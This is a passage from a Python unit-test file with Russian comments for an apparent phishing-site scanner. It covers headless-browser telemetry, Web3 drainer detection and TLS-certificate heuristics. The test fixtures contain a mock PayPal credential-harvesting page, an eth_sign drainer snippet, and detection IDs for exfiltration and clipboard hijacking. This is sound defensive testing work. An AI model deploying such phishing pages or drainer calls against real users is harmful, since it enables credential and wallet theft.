        tel_ids = {f.id for f in hl_tel.findings}
        self.assertIn("HEADLESS_CLIPBOARD_HIJACK", tel_ids)
        self.assertIn("HEADLESS_WEB3_DRAINER_CALL", tel_ids)
        self.assertIn("HEADLESS_RUNTIME_EXFIL", tel_ids)
        self.assertIn("HEADLESS_SSRF_SUBREQUEST_BLOCKED", tel_ids)
        self.assertIn("HEADLESS_FOREIGN_POST_EXFIL", tel_ids)

        # 2) Полный сквозной тест авто-эскалации: Stage 1 получает пустой SPA-загрузчик,
        # Stage 2 (Playwright) рендерит скрытую форму PayPal + Web3-дрейнер -> ВСЕ анализаторы перезапускаются!
        spa_stage1 = FetchResult(
            final_url="https://cloaked-spa-portal.org/app",
            status_code=200,
            content_type="text/html; charset=utf-8",
            ip_address="93.184.216.34",
            ssl_valid=True,
            html_text='<html><body><div id="root"></div><script src="https://cloaked-spa-portal.org/app.js"></script></body></html>',
            external_script_urls=["https://cloaked-spa-portal.org/app.js"],
            external_scripts_content=["console.log('booting');"],
        )
        rendered_stage2 = HeadlessInspectResult(
            executed=True,
            rendered_html=(
                "<html><head><title>PayPal Account Verification</title></head>"
                "<body><h1>Sign in to PayPal</h1>"
                "<form><input type='password' name='pw'></form>"
                "<script>window.ethereum.request({method:'eth_sign'});</script>"
                "</body></html>"
            ),
            dynamic_scripts=["window.ethereum.request({method:'eth_sign'});"],
            intercepted_web3_calls=[{"method": "eth_sign", "params": '["0xdead","0xaa"]'}],
        )
        evaluate_headless_telemetry(rendered_stage2, spa_stage1.final_url)

        with patch("backend.main.safe_fetch_page", return_value=spa_stage1), patch(
            "backend.main.inspect_with_headless_browser",
            return_value=rendered_stage2,
        ) as mock_hl:
            rep = asyncio.run(
                execute_scan(
                    ScanRequest(
                        url="https://cloaked-spa-portal.org/app",
                        force_rescan=True,
                    )
                )
            )
            self.assertEqual(mock_hl.call_count, 1)
            rep_ids = {f.id for f in rep.findings}
            self.assertEqual(rep.verdict, "CRITICAL")
            self.assertEqual(rep.risk_score, 100)
            self.assertIn("DOM_TITLE_BRAND_MISMATCH", rep_ids)
            self.assertIn("WEB3_PERMIT_BLIND_SIGN", rep_ids)
            self.assertIn("HEADLESS_WEB3_DRAINER_CALL", rep_ids)
            self.assertIn("COMPOUND_CREDENTIAL_PHISHING", rep_ids)

    # =========================================================================
    # 30. Анализ TLS Issuer, DV vs OV/EV и фишинговых SAN-кластеров (0 FP на certbot и Wix/Tilda)
    # =========================================================================
    def test_tls_issuer_dv_ov_rdap_blindspot_and_phishing_san_cluster(self) -> None:
        from backend.fetcher import _extract_cert_metadata

        class _FakeSslSock:
            def __init__(self, cert_dict: dict) -> None:
                self._cert = cert_dict

            def getpeercert(self) -> dict:
                return self._cert

        # 1) Извлечение метаданных DV vs OV/EV из getpeercert()
        dv_sock = _FakeSslSock(
            {
                "issuer": ((("countryName", "US"),), (("organizationName", "Let's Encrypt"),), (("commonName", "E5"),)),
                "subject": ((("commonName", "cabinet-check.ru"),),),
                "subjectAltName": (("DNS", "cabinet-check.ru"), ("DNS", "*.cabinet-check.ru")),
            }
        )
        _age_dv, san_dv, issuer_dv, is_dv_flag = _extract_cert_metadata(dv_sock)  # type: ignore[arg-type]
        self.assertEqual(issuer_dv, "Let's Encrypt")
        self.assertTrue(is_dv_flag)
        self.assertEqual(san_dv, ["cabinet-check.ru"])

        ov_sock = _FakeSslSock(
            {
                "issuer": ((("organizationName", "DigiCert Inc"),),),
                "subject": ((("organizationName", "Example Bank PJSC"),), (("commonName", "online.example-bank.ru"),)),
                "subjectAltName": (("DNS", "online.example-bank.ru"),),
            }
        )
        _age_ov, _san_ov, issuer_ov, is_ov_dv_flag = _extract_cert_metadata(ov_sock)  # type: ignore[arg-type]
        self.assertEqual(issuer_ov, "DigiCert Inc")
        self.assertFalse(is_ov_dv_flag)

        # 2) Совместимость со старыми 6-элементными и новыми 10-элементными моками hop_fetcher + обогащение ssl_tls
        def legacy_6_hop(_url: str, _max_b: int, _timeout: float = 5.0):
            return (
                200,
                {"content-type": "text/html; charset=utf-8"},
                b"<html><body><h1>Info</h1></body></html>",
                "93.184.216.34",
                True,
                None,
            )

        def full_10_hop(_url: str, _max_b: int, _timeout: float = 5.0):
            return (
                200,
                {"content-type": "text/html; charset=utf-8"},
                b"<html><body><form><input type='password'></form></body></html>",
                "93.184.216.34",
                True,
                None,
                14,
                ["cabinet-check.ru", "auth.cabinet-check.ru"],
                "Let's Encrypt",
                True,
            )

        with patch("backend.fetcher.HAS_AIODNS", False), patch(
            "backend.fetcher.socket.getaddrinfo",
            return_value=[(2, 1, 6, "", ("93.184.216.34", 443))],
        ):
            rep_legacy = asyncio.run(
                execute_scan(
                    ScanRequest(url="https://legacy-6-hop.example/", force_rescan=True),
                    hop_fetcher=legacy_6_hop,
                )
            )
            self.assertEqual(rep_legacy.verdict, "SAFE")
            self.assertIsNone(rep_legacy.network.ssl_issuer)
            self.assertEqual(rep_legacy.network.ssl_san_count, 0)

            # 3) Свежий DV (14ч <= 72ч) при слепой зоне RDAP (None) + сбор пароля -> NET_FRESH_TLS_CERT (+18) + COMPOUND
            rep_fresh_dv = asyncio.run(
                execute_scan(
                    ScanRequest(url="https://cabinet-check.ru/login", force_rescan=True),
                    hop_fetcher=full_10_hop,
                )
            )
            fresh_ids = {f.id for f in rep_fresh_dv.findings}
            self.assertIn("NET_FRESH_TLS_CERT", fresh_ids)
            self.assertIn("COMPOUND_CREDENTIAL_PHISHING", fresh_ids)
            self.assertIn(rep_fresh_dv.verdict, {"DANGEROUS", "CRITICAL"})
            self.assertEqual(rep_fresh_dv.recommended_action, "hard_block")
            self.assertEqual(rep_fresh_dv.network.ssl_issuer, "Let's Encrypt")
            self.assertEqual(rep_fresh_dv.network.ssl_san_count, 2)
            ssl_chk = {c.id: c for c in rep_fresh_dv.checks}["ssl_tls"]
            self.assertEqual(ssl_chk.detail, "Действительный HTTPS (Let's Encrypt • возраст: 14 ч. • SAN: 2)")

            # 4) Автопродление Let's Encrypt (14ч) на зрелом сайте (RDAP >= 180 дн.) с формой пароля -> SAFE (0 FP!)
            rep_mature_certbot = asyncio.run(
                execute_scan(
                    ScanRequest(
                        url="https://mature-company.ru/login",
                        simulated_domain_age_days=240,
                        force_rescan=True,
                    ),
                    hop_fetcher=full_10_hop,
                )
            )
            mature_ids = {f.id for f in rep_mature_certbot.findings}
            self.assertNotIn("NET_FRESH_TLS_CERT", mature_ids)
            self.assertNotIn("COMPOUND_CREDENTIAL_PHISHING", mature_ids)
            self.assertEqual(rep_mature_certbot.verdict, "SAFE")

        # 5) OV/EV сертификат (ssl_is_dv=False) при RDAP=None и возрасте 12ч НЕ даёт NET_FRESH_TLS_CERT
        ov_fetch = FetchResult(
            final_url="https://corp-portal.de/login",
            status_code=200,
            content_type="text/html; charset=utf-8",
            ip_address="93.184.216.34",
            ssl_valid=True,
            ssl_cert_age_hours=12,
            ssl_issuer="DigiCert Inc",
            ssl_is_dv=False,
            ssl_cert_san_domains=["corp-portal.de"],
            html_text="<html><body><form><input type='password'></form></body></html>",
        )
        with patch("backend.main.safe_fetch_page", return_value=ov_fetch):
            rep_ov = asyncio.run(execute_scan(ScanRequest(url="https://corp-portal.de/login", force_rescan=True)))
            self.assertNotIn("NET_FRESH_TLS_CERT", {f.id for f in rep_ov.findings})
            self.assertEqual(rep_ov.verdict, "SAFE")

        # 6) Конструктор сайтов (Wix/Tilda shared-сертификат с 20 обычными .com/.ru доменами) -> НЕТ FP!
        site_builder_sans = [f"client-shop-{i}.ru" for i in range(10)] + [f"studio-design-{i}.com" for i in range(10)]
        builder_fetch = FetchResult(
            final_url="https://client-shop-0.ru/account",
            status_code=200,
            content_type="text/html; charset=utf-8",
            ip_address="93.184.216.34",
            ssl_valid=True,
            ssl_cert_age_hours=500,
            ssl_issuer="Google Trust Services",
            ssl_is_dv=True,
            ssl_cert_san_domains=site_builder_sans,
            html_text="<html><body><form><input type='password'></form></body></html>",
        )
        with patch("backend.main.safe_fetch_page", return_value=builder_fetch):
            rep_builder = asyncio.run(
                execute_scan(
                    ScanRequest(
                        url="https://client-shop-0.ru/account",
                        simulated_domain_age_days=90,
                        force_rescan=True,
                    )
                )
            )
            self.assertNotIn("NET_SUSPICIOUS_MULTI_SAN_CERT", {f.id for f in rep_builder.findings})
            self.assertEqual(rep_builder.verdict, "SAFE")

        # 7) Фишинговый SAN-кластер (>= 3 сторонних доменов в .xyz/.top или с login-*/verify-*/-auth) -> срабатывает!
        phish_cluster_fetch = FetchResult(
            final_url="https://cabinet-entry.org/signin",
            status_code=200,
            content_type="text/html; charset=utf-8",
            ip_address="93.184.216.34",
            ssl_valid=True,
            ssl_cert_age_hours=200,
            ssl_issuer="Google Trust Services",
            ssl_is_dv=True,
            ssl_cert_san_domains=[
                "cabinet-entry.org",
                "promo-drop-1.xyz",
                "airdrop-claim-2.top",
                "login-bankportal.com",
            ],
            html_text="<html><body><form><input type='password'></form></body></html>",
        )
        with patch("backend.main.safe_fetch_page", return_value=phish_cluster_fetch):
            rep_cluster = asyncio.run(
                execute_scan(
                    ScanRequest(
                        url="https://cabinet-entry.org/signin",
                        simulated_domain_age_days=60,
                        force_rescan=True,
                    )
                )
            )
            cluster_ids = {f.id for f in rep_cluster.findings}
            self.assertIn("NET_SUSPICIOUS_MULTI_SAN_CERT", cluster_ids)
            self.assertIn("COMPOUND_CREDENTIAL_PHISHING", cluster_ids)
            self.assertIn(rep_cluster.verdict, {"DANGEROUS", "CRITICAL"})


if __name__ == "__main__":
    unittest.main()
